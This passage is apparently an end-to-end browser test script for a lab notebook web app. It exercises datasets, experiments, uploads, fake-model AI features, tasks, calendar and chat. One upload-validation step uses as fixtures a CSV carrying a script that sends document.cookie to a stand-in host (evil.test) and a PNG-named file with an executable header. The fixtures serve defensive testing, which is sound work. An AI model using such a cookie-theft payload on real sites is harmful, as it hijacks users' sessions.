  await P.getByText('+ Paste a table from Excel or Sheets').click();
  const ct = { NT: { GAPDH: [17.9, 18.0, 18.1], KDM5B: [24.1, 24.3, 24.2] }, sgKDM5B: { GAPDH: [18.0, 18.1, 17.9], KDM5B: [26.9, 27.1, 27.0] } };
  const lines = ['Sample\tCondition\tTarget\tCt'];
  let n = 1;
  for (const [cond, targets] of Object.entries(ct)) for (let r = 0; r < 3; r++, n++) for (const [t, v] of Object.entries(targets)) lines.push(`S${n}\t${cond}\t${t}\t${v[r]}`);
  await P.fill('#paste-name', 'qPCR knockdown check');
  await P.fill('#paste-table', lines.join('\n'));
  await P.getByRole('button', { name: 'Add and check it' }).click();
  await P.waitForURL(/\/datasets\/[0-9a-f-]{36}/, { timeout: 20_000 });
  await expectText(P, 'qPCR knockdown (ΔΔCt)');
  await expectText(P, 'sgKDM5B knocks KDM5B down by 85.6%');
  await P.fill('#kd', '90');
  await P.getByRole('button', { name: 'Recheck' }).click();
  await expectText(P, 'below your 90% bar');
  await P.goto(`${BASE}/start`);
  await expectText(P, 'Data you will build on');
  await expectText(P, 'qPCR knockdown check');
});
await step('type a table into an experiment, edit it, and the old value is in the activity log', async () => {
  await P.goto(`${BASE}/experiments/${ids.experiment}`);
  await P.getByText('+ Type a table').click();
  const grid = P.locator('[data-table-editor]');
  await grid.locator('[data-cell="0-1"]').fill('Temperature');
  await grid.locator('[data-cell="1-0"]').fill('S-001');
  await grid.locator('[data-cell="1-1"]').fill('25');
  await grid.locator('[data-cell="1-1"]').press('Enter');
  assert(await P.evaluate(() => document.activeElement?.dataset.cell) === '2-1', 'Enter does not move down');
  assert((await P.getByText(/^Speak into Temperature/).count()) === 0, 'the dictation button covers the table');
  // A block copied from Excel lands on the cell and grows the table.
  await grid.locator('[data-cell="2-0"]').evaluate((el) => {
    const data = new DataTransfer();
    data.setData('text/plain', 'S-002\t-4.5\nS-003\t30\n');
    el.dispatchEvent(new ClipboardEvent('paste', { clipboardData: data, bubbles: true, cancelable: true }));
  });
  await P.fill('#table-name', 'Typed temperatures');
  await grid.getByRole('button', { name: 'Save table' }).click();
  await P.waitForURL(/\/datasets\/[0-9a-f-]{36}$/, { timeout: 20_000 });
  await expectText(P, '3 rows · 2 columns');
  ids.typed = idFrom(P.url());
  await P.getByRole('link', { name: 'Edit table' }).click();
  await P.locator('[data-table-editor] [data-cell="3-1"]').fill('31');
  await P.locator('[data-table-editor]').getByRole('button', { name: 'Save table' }).click();
  await P.waitForURL(/\/datasets\/[0-9a-f-]{36}$/, { timeout: 20_000 });
  await expectText(P, '31');
  await P.goto(`${BASE}/activity`);
  await expectText(P, 'Temperature row 3: 30 → 31');
});
await step('a table from an uploaded file is edited as a copy; the original keeps its values', async () => {
  await P.goto(`${BASE}/datasets/${ids.dataset}?edit=1`);
  await P.locator('[data-table-editor] [data-cell="1-0"]').fill('777');
  await P.getByRole('button', { name: 'Save as a copy' }).click();
  await P.waitForURL((u) => /\/datasets\//.test(u.pathname) && !u.pathname.includes(ids.dataset), { timeout: 20_000 });
  await expectText(P, '(edited copy)');
  await expectText(P, '777');
  await P.goto(`${BASE}/datasets/${ids.dataset}`);
  assert(!(await P.locator('main').innerText()).includes('777'), 'the original table changed');
});
await step('the experiment form asks for no results or conclusions', async () => {
  await P.goto(`${BASE}/experiments/${ids.experiment}/edit`);
  await P.locator('#notes').waitFor();
  assert((await P.locator('#summary, #conclusion').count()) === 0, 'the results fields are still there');
});
await step('upload an image and a PDF to the experiment', async () => {
  await P.goto(`${BASE}/experiments/${ids.experiment}`);
  // No wait: choosing files before the page's scripts load must still upload.
  await P.setInputFiles(`#upload-${ids.experiment}`, [file('cuvette.png', 'image/png', png), file('notes.pdf', 'application/pdf', pdf)]);
  await expectText(P, 'notes.pdf', 20_000);
  await P.reload();
  await expectText(P, 'cuvette.png');
});
await step('refuse an executable upload', async () => {
  await P.setInputFiles(`#upload-${ids.experiment}`, file('virus.exe', 'application/x-msdownload', Buffer.from('MZ')));
  await expectText(P, 'virus.exe');
  await P.waitForTimeout(1500);
  // The refusal itself (415) is the expected outcome, not a console fault.
  stepErrors = stepErrors.filter((e) => !e.includes('status of 415'));
  await P.reload();
  assert(!(await P.locator('main a', { hasText: 'virus.exe' }).count()), 'an .exe was accepted');
});
await step('disguised and damaged files are refused by what is inside them, not their names', async () => {
  const fakes = [
    file('results.png', 'image/png', Buffer.concat([Buffer.from('MZ'), Buffer.alloc(200)])),
    file('readings.csv', 'text/csv', Buffer.from('<html><script>document.location="//evil.test?c="+document.cookie</script></html>')),
    file('method.pdf', 'application/pdf', pdf.subarray(0, 40)),
  ];
  for (const fake of fakes) {
    await P.setInputFiles(`#upload-${ids.experiment}`, fake);
    await expectText(P, fake.name);
  }
  await P.waitForTimeout(1500);
  stepErrors = stepErrors.filter((e) => !e.includes('status of 415'));
  await P.reload();
  for (const fake of fakes) {
    assert(!(await P.locator('main a', { hasText: fake.name }).count()), `${fake.name} was accepted`);
  }
  // A genuine file comes back typed by its contents, and sandboxed.
  const page = await P.locator('main a', { hasText: 'cuvette.png' }).first().getAttribute('href');
  assert(/^\/files\/[0-9a-f-]{36}$/.test(page), `cuvette.png opens ${page}`);
  const href = page.replace('/files/', '/api/files/');
  const headers = await P.evaluate(async (url) => Object.fromEntries((await fetch(url)).headers), href);
  assert(headers['content-type'] === 'image/png', `served as ${headers['content-type']}`);
  assert(headers['x-content-type-options'] === 'nosniff', 'no nosniff');
  assert(/sandbox/.test(headers['content-security-policy'] ?? ''), 'not sandboxed');
});
await step('attach a link, add a note, change status, post a message', async () => {
  await P.fill('#link-url', 'https://docs.google.com/spreadsheets/d/1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms/edit');
  await P.fill('#link-label', 'Raw readings sheet');
  await P.getByRole('button', { name: 'Attach link' }).click();
  await expectText(P, 'Raw readings sheet');
  await P.fill('#note-body', 'Reading 4 looked low, bubble on the ring.');
  await P.getByRole('button', { name: 'Add note' }).click();
  await expectText(P, 'bubble on the ring');
  await P.selectOption('#status-change', 'needs_investigation');
  await P.getByRole('button', { name: 'Update' }).click();
  await expectText(P, 'Needs investigation');
  await P.fill('#new-message', 'Can someone repeat this tomorrow?');
  await P.getByRole('button', { name: 'Post message' }).click();
  await expectText(P, 'repeat this tomorrow');
});
await step('format a note: bold, italic, a list and an indent, with the bar and the keyboard', async () => {
  // A fresh page: the previous step's saves can still be redrawing this one.
  await P.goto(`${BASE}/experiments/${ids.experiment}`);
  await settled(P);
  const box = P.locator('#note-body');
  await box.click();
  const bar = P.locator('[data-format-bar]');
  await bar.getByRole('button', { name: 'Bold' }).waitFor({ timeout: 5000 });
  await box.pressSequentially('Spin');
  await box.press('Shift+Home');
  await bar.getByRole('button', { name: 'Bold' }).click();
  await box.press('End');
  await box.pressSequentially(' at ');
  await box.press('ControlOrMeta+i');
  await box.pressSequentially('4 C');
  await box.press('End');
  await box.press('Shift+Enter');
  await bar.getByRole('button', { name: 'Numbered list' }).click();
  await box.pressSequentially('thaw');
  await box.press('Enter');
  await box.pressSequentially('spin');
  await box.press('Enter');
  await box.press('Enter');
  await box.pressSequentially('slow');
  await bar.getByRole('button', { name: 'Indent' }).click();
  const typed = await box.inputValue();
  assert(typed === '**Spin** at *4 C*\n1. thaw\n2. spin\n  slow', `typed ${JSON.stringify(typed)}`);
  await P.getByRole('button', { name: 'Add note' }).click();
  const note = P.locator('#main strong', { hasText: 'Spin' }).first();
  await note.waitFor({ timeout: 10_000 });
  assert(await P.locator('#main em', { hasText: '4 C' }).count(), 'italic not shown');
  await expectText(P, 'thaw');
  assert(!(await P.locator('#main').innerText()).includes('**Spin**'), 'the markers show instead of bold');
});
await step('edit the experiment', async () => {
  await P.goto(`${BASE}/experiments/${ids.experiment}/edit`);
  await P.fill('#nextSteps', 'Repeat with batch 2.');
  await P.getByRole('button', { name: /Save/ }).last().click();
  await P.waitForURL(new RegExp(`/experiments/${ids.experiment}$`), { timeout: 20_000 });
  await expectText(P, 'Repeat with batch 2.');
  assert((await bodyText(P)).includes('Raw readings sheet'), 'editing dropped the attached link');
});
await step('run it again (a repeat)', async () => {
  const again = P.getByRole('link', { name: /Run (it )?again|Repeat/i }).first();
  await again.click();
  await P.waitForURL(/experiments\/new/, { timeout: 15_000 });
  assert((await P.inputValue('#title')).length > 0, 'repeat did not prefill the title');
  await P.fill('#title', 'Extract batch 1 at 25 C, repeat');
  await P.getByRole('button', { name: 'Save experiment' }).click();
  await P.waitForURL(/\/experiments\/[0-9a-f-]{36}$/, { timeout: 20_000 });
  ids.repeat = idFrom(P.url());
  await expectText(P, 'Temperature');
});
await step('AI fills the experiment form from a description', async () => {
  await clearFake(MODEL);
  await P.goto(`${BASE}/projects/${ids.project}/experiments/new`);
  await P.locator('form textarea').first().fill('Ran batch 3 at 25 C today with the ring method, data on the lab PC.');
  await P.getByRole('button', { name: 'Fill in the form' }).click();
  await P.waitForFunction(() => document.querySelector('#title')?.value?.length > 0, null, { timeout: 20_000 });
  const sent = (await fakeLog(MODEL)).at(-1);
  assert(sent?.body?.output_config?.format?.type === 'json_schema', 'fill did not use structured output');
  assert(sent.headers['x-api-key'] === 'sk-ant-fake', 'API key not sent');
});
await step('AI analysis of an experiment', async () => {
  await P.goto(`${BASE}/experiments/${ids.experiment}/analysis`);
  await P.getByRole('button', { name: 'Analyse with LabBot' }).click();
  await expectText(P, 'Fake summary', 30_000);
});
await step('AI analysis reports a model outage honestly', async () => {
  await fetch(`${MODEL}/__fail-next`, { method: 'POST' });
  await P.goto(`${BASE}/experiments/${ids.experiment}/analysis`);
  await P.getByRole('button', { name: 'Analyse with LabBot' }).click();
  await expectText(P, 'No analysis was generated', 30_000);
});
await step('AI analysis reports a refusal honestly', async () => {
  await fetch(`${MODEL}/__refuse-next`, { method: 'POST' });
  await P.reload();
  await P.getByRole('button', { name: 'Analyse with LabBot' }).click();
  await expectText(P, 'declined', 30_000);
});
await step('a Google Sheet becomes the run\'s data, and Refresh brings in what changed', async () => {
  const sheet = { id: 'fakeSheetId123456', name: 'Plate readings', mimeType: 'application/vnd.google-apps.spreadsheet' };
  const linked = await P.evaluate(
    async (body) => (await fetch('/api/drive/sheets', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) })).json(),
    { accessToken: 'fake-token', experimentId: ids.experiment, sheet },
  );
  assert(linked.fileId && linked.datasetId, `link: ${JSON.stringify(linked)}`);
  ids.sheetFile = linked.fileId;
  await P.goto(`${BASE}/datasets/${linked.datasetId}`);
  const before = await bodyText(P);
  await P.goto(`${BASE}/experiments/${ids.experiment}`);
  await expectText(P, 'Plate readings.xlsx');
  await expectText(P, 'Refresh from Google Sheets');
  const refreshed = await P.evaluate(
    async (body) => (await fetch('/api/drive/sheets/refresh', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) })).json(),
    { accessToken: 'fake-token', fileId: linked.fileId },
  );
  assert(refreshed.datasets === 1, `refresh: ${JSON.stringify(refreshed)}`);
  await P.goto(`${BASE}/datasets/${linked.datasetId}`);
  const after = await bodyText(P);
  assert(before !== after, 'the dataset did not change after refreshing');
  // Someone Google will not let read the Sheet is told why, not given a stale copy.
  const denied = await P.evaluate(
    async (body) => {
      const r = await fetch('/api/drive/sheets/refresh', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });
      return { status: r.status, ...(await r.json()) };
    },
    { accessToken: 'denied', fileId: linked.fileId },
  );
  assert(denied.status === 502 && /link it yourself/.test(denied.error), JSON.stringify(denied));
  // Only Sheets can be linked as data.
  const wrong = await P.evaluate(
    async (body) => (await fetch('/api/drive/sheets', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) })).json(),
    { accessToken: 'fake-token', experimentId: ids.experiment, sheet: { ...sheet, mimeType: 'application/pdf' } },
  );
  assert(/Pick a Google Sheet/.test(wrong.error ?? ''), JSON.stringify(wrong));
  // The refusal and the wrong file type above were asked for.
  stepErrors = stepErrors.filter((e) => !/sheets\/refresh|status of 502|status of 400/.test(e));
});
await step('ask the project assistant', async () => {
  await P.goto(`${BASE}/projects/${ids.project}/assistant`);
  await P.fill('#question', 'What have we learned about batch 1?');
  await P.getByRole('button', { name: 'Ask', exact: true }).click();
  await expectText(P, 'Fake answer', 30_000);
});
await step('project subpages render', async () => {
  for (const sub of ['', '/timeline', '/memory', '/samples', '/updates', '/literature', '/discussion']) {
    // Let each page settle first: a goto fired while the previous page's
    // router is still starting can be overtaken by that router's own request.
    const r = await P.goto(`${BASE}/projects/${ids.project}${sub}`, { waitUntil: 'networkidle' });
    assert(!r || r.status() === 200, `${sub || '/'} status ${r?.status()}`);
    // The old discussion address is redirected to the project's chat channel.
    if (sub === '/discussion') {
      // It may already have forwarded by now, or be about to: poll the address.
      for (let i = 0; i < 30 && !/\/chat\?c=/.test(P.url()); i++) await P.waitForTimeout(500);
      assert(/\/chat\?c=/.test(P.url()), `the old discussion address stayed at ${P.url()}`);
      await P.waitForLoadState('load').catch(() => {});
    }
  }
  const r = await P.goto(`${BASE}/projects/${ids.project}/compare?ids=${ids.experiment},${ids.repeat}`);
  assert(!r || r.status() === 200, `compare status ${r?.status()}`);
  await expectText(P, 'Differences');
});


// ── 4. daily work: samples, inventory, tasks, calendar, chat, files, docs ──

console.log('\nDaily work');
await step('create a sample and see it on the project', async () => {
  await P.goto(`${BASE}/samples/new`);
  await P.fill('#code', 'SITE-A-01');
  await P.fill('#description', 'Topsoil extract, site A');
  await P.selectOption('#projectId', ids.project);
  await P.getByRole('button', { name: 'Create sample' }).click();
  await P.waitForURL(/\/samples\/[0-9a-f-]{36}$/, { timeout: 20_000 });
  ids.sample = idFrom(P.url());
  await P.goto(`${BASE}/projects/${ids.project}/samples`);
  await expectText(P, 'SITE-A-01');
});
await step('a range of samples is created at once, existing IDs left alone', async () => {
  await P.goto(`${BASE}/samples/new`);
  await P.fill('#code', 'BULK-01 to BULK-05\nsite-a-01');
  await P.selectOption('#projectId', ids.project);
  await P.getByRole('button', { name: 'Create samples' }).click();
  await P.waitForURL(/\/samples\?created=5/, { timeout: 20_000 });
  await expectText(P, 'Created 5 samples');
  await expectText(P, 'left as they were: SITE-A-01');
  for (const code of ['BULK-01', 'BULK-03', 'BULK-05']) await expectText(P, code);
});
await step('add an inventory item', async () => {
  await P.goto(`${BASE}/inventory/new`);
  await P.fill('#name', 'Platinum ring, 6 cm');
  await P.fill('#supplier', 'Krüss');
  await P.fill('#unit', 'ring');
  await P.fill('#reorderAt', '1');
  await P.getByRole('button', { name: 'Add item' }).click();
  await P.waitForURL(/\/inventory\/[0-9a-f-]{36}$/, { timeout: 20_000 });
  ids.item = idFrom(P.url());
  await expectText(P, 'Platinum ring, 6 cm');
});
await step('add a task for the whole lab, then tick it off', async () => {
  await P.goto(`${BASE}/tasks`);
  await P.fill('#task-title', 'Calibrate the tensiometer');
  await P.selectOption('#task-assignee', '__everyone__');
  await P.fill('#task-due', '2026-12-01');
  await P.selectOption('#task-project', ids.project);
  await P.getByRole('button', { name: 'Add task' }).click();
  await expectText(P, 'Calibrate the tensiometer');
  await P.getByRole('checkbox', { name: 'Mark "Calibrate the tensiometer" done' }).first().click();
  // A wrong tick can be taken back from the bar that follows it.
  await P.getByRole('button', { name: 'Undo' }).click();
  await P.getByRole('checkbox', { name: 'Mark "Calibrate the tensiometer" done' }).first().click();
  await P.getByRole('button', { name: 'Undo' }).waitFor({ timeout: 10_000 });
  await P.waitForTimeout(1000);
  await P.reload();
  await expectText(P, 'Done · 1');
  const link = P.locator('a[href^="/tasks/"]', { hasText: 'Calibrate the tensiometer' }).first();
  ids.task = idFrom(await link.getAttribute('href'));
  const r = await P.goto(`${BASE}/tasks/${ids.task}`);
  assert(r.status() === 200, `task page status ${r.status()}`);
});
await step('meeting notes pasted as tasks become one task per line', async () => {
  await P.goto(`${BASE}/tasks`);
  await P.fill('#task-title', '- Order pipette tips\n2. Book the TEM for Friday');
  await P.getByRole('button', { name: 'Add task' }).click();
  await expectText(P, 'Added 2 tasks.');
  await expectText(P, 'Order pipette tips');
  await expectText(P, 'Book the TEM for Friday');
});
await step('add a calendar event and subscribe to the calendar feed', async () => {
  await P.goto(`${BASE}/calendar?d=2026-11-05`);
  await P.fill('#ev-title', 'Ring calibration meeting');
  await P.fill('#ev-date', '2026-11-05');
  await P.fill('#ev-time', '14:00');
  await P.getByRole('button', { name: 'Add', exact: true }).click();
  await expectText(P, 'Ring calibration meeting');
  await P.getByRole('button', { name: 'Get my calendar link' }).click();
  const feed = P.locator('[aria-label="Your private calendar address"]');
  await feed.waitFor({ timeout: 10_000 });
  const url = (await feed.inputValue().catch(() => null)) ?? (await feed.textContent());
  const path = url.replace(/^webcals?:\/\/[^/]+|^https?:\/\/[^/]+/, '');
  const ics = await fetch(BASE + path);
  assert(ics.status === 200, `feed status ${ics.status}`);
  const text = await ics.text();
  assert(text.includes('BEGIN:VCALENDAR') && text.includes('Ring calibration meeting'), 'feed has no event');
  assert(text.includes('Calibrate the tensiometer'), 'feed has no task deadline');
  ids.feed = path;
});
await step('experiments show on the calendar on the day they were run', async () => {
  await P.goto(`${BASE}/calendar?m=2026-10&d=2026-10-20`);
  await P.locator('#main a[href^="/experiments/"]', { hasText: 'Extract batch 1 at 25 C' }).first().waitFor({ timeout: 10_000 });
});
await step('a made-up calendar feed address is refused', async () => {
  const r = await fetch(`${BASE}/api/calendar/not-a-real-token`);
  assert(r.status === 404, `status ${r.status}`);
});
await step('post in #lab chat and attach a file', async () => {
  await P.goto(`${BASE}/chat`);
  await P.fill('#chat-box', 'Tensiometer is free after 3pm');
  await P.getByRole('button', { name: 'Send' }).click();
  await expectText(P, 'Tensiometer is free after 3pm');
  await P.locator('[aria-label="Choose files to attach"]').setInputFiles(file('plot.png', 'image/png', png));
  await expectText(P, 'plot.png', 15_000);
  await P.getByRole('button', { name: 'Send' }).click().catch(() => {});
  await P.reload();
  await expectText(P, 'Tensiometer is free after 3pm');
});
await step('a chat message links its EXP number and is saved to the experiment it is about', async () => {
  await P.goto(`${BASE}/chat?c=${ids.project}`);
  const said = `EXP-001 drifted after sample 6, ring was dirty ${stamp}`;
  await P.fill('#chat-box', said);
  await P.getByRole('button', { name: 'Send' }).click();
  // The number is a link to the run, in this project's channel.
  const link = P.locator('a', { hasText: 'EXP-001' }).first();
  await link.waitFor({ timeout: 15_000 });
  assert((await link.getAttribute('href')) === `/experiments/${ids.experiment}`, `EXP-001 links to ${await link.getAttribute('href')}`);
  // Keyboard reachable: focusing the message shows its actions.
  const message = P.locator('div[tabindex="-1"]', { hasText: said }).last();
  await message.focus();
  await message.getByRole('button', { name: 'Save to record' }).click();
  await P.locator(`select[id^="save-"]`).selectOption(ids.experiment);
  await P.getByRole('button', { name: 'Save as a note' }).click();
  await expectText(P, 'Saved to EXP-001');
  await P.goto(`${BASE}/experiments/${ids.experiment}`);
  await expectText(P, said);
  await expectText(P, 'From the Tensiometer Surface Study channel');
});
await step('the first Tab reaches "Skip to main content", which lands on the page', async () => {
  await P.goto(`${BASE}/dashboard`);
  await P.keyboard.press('Tab');
  const first = await P.evaluate(() => document.activeElement?.textContent?.trim());
  assert(first === 'Skip to main content', `first Tab reached: ${first}`);
  await P.keyboard.press('Enter');
  const landed = await P.evaluate(() => document.activeElement?.id);
  assert(landed === 'main', `skip link landed on: ${landed}`);
});
await step('upload to Files, then file it under the project', async () => {
  await P.goto(`${BASE}/files`);
  await P.locator('input[aria-label="Choose files to upload"]').setInputFiles(file('lab-safety.txt', 'text/plain', Buffer.from('Wear goggles.')));
  // Wait for the upload itself, not a heading that is always on the page.
  const listed = P.locator('#main li', { has: P.locator('a[data-file-link]', { hasText: 'lab-safety.txt' }) });
  for (let i = 0; i < 20 && !(await listed.count()); i++) {
    await P.waitForTimeout(500);
    await P.reload();
  }
  const row = listed.first();
  await row.locator('[data-file-options] > summary').click();
  await row.getByRole('button', { name: 'File under…' }).click();
  await row.locator('select[name=target]').selectOption(`project:${ids.project}`);
  await row.locator('input[name=folder]').fill('Metadata');
  await row.getByRole('button', { name: 'File it' }).click();
  await P.waitForTimeout(1500);
  await P.goto(`${BASE}/projects/${ids.project}`);
  await expectText(P, 'lab-safety.txt');
});
await step('write a document, export it as Word, email it', async () => {
  await clearFake(MAIL);
  await P.goto(`${BASE}/files`);
  await P.getByRole('button', { name: 'New document' }).click();
  await P.waitForURL(/\/docs\/[0-9a-f-]{36}/, { timeout: 15_000 });
  ids.doc = idFrom(P.url());
  const saved = P.waitForResponse((r) => r.url().includes(`/api/docs/${ids.doc}`) && r.request().method() !== 'GET', { timeout: 15_000 });
  await P.fill('#doc-title', 'Tensiometer SOP draft');
  await P.fill('#doc-body', '# Steps\n\n1. Flame the ring\n2. Zero the balance');
  assert((await saved).ok(), 'autosave failed');
  await P.waitForTimeout(2500);
  await P.reload();
  assert((await P.inputValue('#doc-title')) === 'Tensiometer SOP draft', 'title did not save');
  const docx = await browserFetch(P, `/api/docs/${ids.doc}/docx`);
  assert(docx.status === 200, `docx status ${docx.status}`);
  assert(docx.head.startsWith('PK'), 'export is not a Word file');
  await P.locator('fieldset input[type=checkbox]').first().check();
  await P.getByRole('button', { name: /^(Send|Email)/ }).last().click();
  await expectText(P, 'as a Word attachment', 15_000);
  const sent = await waitForEmail(piEmail);
  assert((sent.attachments ?? []).length === 1, 'no attachment on the email');
});
await step('AI suggests an edit to a document', async () => {
  await P.fill('#revise-instruction', 'Add a safety step');
  await P.getByRole('button', { name: 'Suggest an edit' }).click();
  await P.getByRole('button', { name: 'Accept' }).waitFor({ timeout: 30_000 });
  await P.getByRole('button', { name: 'Accept' }).click();
  await expectText(P, 'Saved', 15_000);
});
await step('generate a research update and export slides', async () => {
  await P.goto(`${BASE}/projects/${ids.project}/updates`);
  await P.locator('input[name=ids]').first().check();
  await P.getByRole('button', { name: 'Generate research update' }).click();
  await P.waitForURL(/\/updates\/[0-9a-f-]{36}/, { timeout: 30_000 });
  ids.update = idFrom(P.url());
  const pptx = await browserFetch(P, `/api/updates/${ids.update}/pptx`);
  assert(pptx.status === 200, `pptx status ${pptx.status}`);
  assert(pptx.head.startsWith('PK'), 'not a PowerPoint file');
});
await step('search finds records, files and messages', async () => {
  for (const q of ['Tensiometer', 'SITE-A-01', 'bubble']) {
    await P.goto(`${BASE}/search?q=${encodeURIComponent(q)}`);
    const text = await bodyText(P);
    assert(!/No results|Nothing found/i.test(text), `no results for ${q}`);
  }
});
await step('activity log shows what happened', async () => {
  await P.goto(`${BASE}/activity`);
  const text = await bodyText(P);
  for (const want of ['Tensiometer Surface Study', 'Extract batch 1 at 25 C']) assert(text.includes(want), `activity missing ${want}`);
});
await step('record check, overview and start-here pages', async () => {
  for (const path of ['/experiments/record-check', '/actions', '/dashboard', '/experiments', '/protocols', '/samples', '/inventory', '/updates', '/team', '/settings', '/billing', '/start']) {
    const r = await P.goto(BASE + path);
    assert(r.status() === 200, `${path} status ${r.status()}`);
  }
});
await step('catch-up briefing on Start here (AI)', async () => {
  await P.goto(`${BASE}/start`);
  await P.getByRole('button', { name: 'Catch me up' }).click();
  await expectText(P, 'Fake briefing', 30_000);
});
await step('LabBot panel answers a question (streaming)', async () => {
  await P.goto(`${BASE}/dashboard`);
  await P.getByRole('button', { name: 'Ask LabBot' }).click();
  await P.fill('#labbot-question', 'Where is the raw data for batch 1?');
  await P.locator('#labbot-panel').getByRole('button', { name: 'Send' }).click();
  await expectText(P, 'Fake LabBot answer', 30_000);
});

await step('LabBot commands: / lists them, /help explains, Up brings back the last question, /new clears', async () => {
  const panel = P.locator('#labbot-panel');
  const box = P.locator('#labbot-question');
  await box.fill('/');
  await P.locator('[data-labbot-commands]').waitFor({ timeout: 5000 });
  assert((await P.locator('[data-labbot-commands] li').count()) >= 4, 'the command list is short');
  await box.fill('/help');
  await box.press('Enter');
  await expectText(panel, 'Press ↑ in an empty box');
  // The question asked in the step before is one Up away.
  await box.fill('');
  await box.press('ArrowUp');
  assert((await box.inputValue()).includes('raw data for batch 1'), `Up gave ${JSON.stringify(await box.inputValue())}`);
  await box.fill('/new');
  await box.press('Enter');
  assert(!(await panel.innerText()).includes('Fake LabBot answer'), '/new left the conversation');
});
await step('LabBot fills things in: nothing saved until each card is saved, a run opens in the form', async () => {
  await P.goto(`${BASE}/dashboard`);
  // The dashboard's shortcut opens LabBot already in fill mode.
  await P.getByRole('button', { name: 'Just tell LabBot' }).click();
  const panel = P.locator('#labbot-panel');
  await P.locator('#labbot-question').waitFor({ timeout: 10_000 });
  assert((await panel.getByRole('button', { name: 'Fill in for me' }).getAttribute('aria-pressed')) === 'true', 'not in fill mode');
  await P.fill('#labbot-question', 'Ran batch 3 at 30 C, noisy after sample 6. Add to EXP-001 that the ring was dirty. Order tips, book the TEM. Register LB-1 to LB-3.');
  await panel.getByRole('button', { name: 'Prepare' }).click();
  await expectText(P, 'Prepared a run, a note', 30_000);
  // Proposals only: nothing exists until a card is saved.
  const tasksBefore = await P.evaluate(async () => (await fetch('/tasks')).text());
  assert(tasksBefore.includes('Add a task') && !tasksBefore.includes('LabBot task: book the TEM'), 'tasks saved before pressing Save');
  await panel.getByRole('button', { name: 'Add this note' }).click();
  await expectText(P, 'Added to EXP-001');
  await panel.getByRole('button', { name: 'Add 2 tasks' }).click();
  await expectText(P, 'Added 2 tasks.');
  await panel.getByRole('button', { name: 'Create 3 samples' }).click();
  await expectText(P, 'Created 3 samples.');
  // Events: one with no day waits for one to be picked.
  const add = panel.getByRole('button', { name: 'Add to calendar' });
  assert(await add.isDisabled(), 'an event with no day could be added');
  await panel.getByLabel('Day for LabBot event: seminar').fill('2026-12-05');
  await add.click();
  await expectText(P, 'Added 2 events to the calendar.');
  await panel.getByRole('button', { name: 'Open in the form to check and save' }).click();
  await P.waitForURL(/\/experiments\/new$/, { timeout: 20_000 });
  await expectText(P, 'LabBot filled in');
  await P.waitForFunction(() => document.querySelector('#title')?.value === 'Batch 3 at 30 C', null, { timeout: 10_000 });
  const conditions = await P.locator('input[name=conditionName]').evaluateAll((els) => els.map((el) => el.value));
  assert(conditions.includes('Temperature'), `conditions after LabBot: ${conditions.join(' | ')}`);
  // Still a form to check: the run is not saved.
  assert(P.url().endsWith('/experiments/new'), 'LabBot saved the experiment itself');
  await P.goto(`${BASE}/tasks`);
  await expectText(P, 'LabBot task: book the TEM');
  await P.goto(`${BASE}/samples`);
  await expectText(P, 'LB-2');
  await P.goto(`${BASE}/calendar?m=2026-12&d=2026-12-03`);
  await expectText(P, 'LabBot event: group meeting');
  await expectText(P, 'LabBot event: seminar');
});
await step('LabBot reads a photo of notes: shrunk in the browser, sent as a picture, nothing typed', async () => {
  await clearFake(MODEL);
  await P.goto(`${BASE}/dashboard`);
  if (!(await P.locator('#labbot-question').isVisible())) await P.getByRole('button', { name: 'Ask LabBot' }).click();
  const panel = P.locator('#labbot-panel');
  // Remembered from the last visit.
  assert((await panel.getByRole('button', { name: 'Fill in for me' }).getAttribute('aria-pressed')) === 'true', 'fill mode was not remembered');
  // A 3000 x 2000 "phone photo", made in the page so it is a real PNG.
  const png = await P.evaluate(() => {
    const c = document.createElement('canvas');
    c.width = 3000;
    c.height = 2000;
    const x = c.getContext('2d');
    x.fillStyle = '#fff';
    x.fillRect(0, 0, 3000, 2000);
    x.fillStyle = '#000';
    x.font = '120px serif';
    x.fillText('relabel freezer box 4', 200, 400);
    return c.toDataURL('image/png').split(',')[1];
  });
  await P.locator('[data-labbot-photo]').setInputFiles({ name: 'notebook.png', mimeType: 'image/png', buffer: Buffer.from(png, 'base64') });
  await panel.getByRole('img', { name: 'notebook.png' }).waitFor({ timeout: 10_000 });
  assert(await panel.getByRole('button', { name: 'Prepare' }).isEnabled(), 'a photo alone cannot be sent');
  await panel.getByRole('button', { name: 'Prepare' }).click();
  await expectText(P, 'One word on the second line was too faint', 30_000);
  const sent = (await fakeLog(MODEL)).filter((r) => r.url === '/v1/messages').at(-1)?.body;
  const image = sent?.messages?.[0]?.content?.find?.((b) => b.type === 'image');
  assert(image?.source?.media_type === 'image/jpeg', `no JPEG reached the model: ${JSON.stringify(image?.source?.media_type)}`);
  // Shrunk: the long edge is cut to 1568 pixels. A JPEG's size is in its SOF marker.
  const jpeg = Buffer.from(image.source.data, 'base64');
  const sof = jpeg.indexOf(Buffer.from([0xff, 0xc0]));
  const [h, w] = [jpeg.readUInt16BE(sof + 5), jpeg.readUInt16BE(sof + 7)];
  assert(w === 1568 && h === 1045, `sent at ${w} x ${h}`);
  await panel.getByRole('button', { name: 'Add this task' }).click();
  await expectText(P, 'Added 1 task.');
});
await step('every AI feature counts toward the month, and Settings says how much is used', async () => {
  await P.goto(`${BASE}/settings`);
  const line = await P.locator('[data-ai-usage]').innerText();
  const used = Number(/([\d,]+) of ([\d,]+) AI requests/.exec(line)?.[1]?.replace(/,/g, '') ?? -1);
  // Analysis three times, the assistant, catch-up, filling a run and LabBot all ran above.
  assert(used >= 6, `usage line: ${line}`);
});
await step('Settings: test the AI connection with one real request', async () => {
  await P.goto(`${BASE}/settings#ai`);
  await P.getByRole('button', { name: 'Test the AI connection' }).click();
  await expectText(P, 'Working.', 30_000);
});
await step('speak into any text box: the words land where the cursor was, and the form takes them', async () => {
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 } });
  await context.addCookies(await P.context().cookies());
  // The test browser has no microphone: a stand-in recogniser "hears" a sentence.
  await context.addInitScript(() => {
    class FakeRecognition {
      start() {
        setTimeout(() => {
          this.onresult?.({ resultIndex: 0, results: [{ isFinal: true, 0: { transcript: 'order more pipette tips' } }] });
          this.onend?.();
        }, 100);
      }
      stop() {
        this.onend?.();
      }
    }
    window.webkitSpeechRecognition = FakeRecognition;
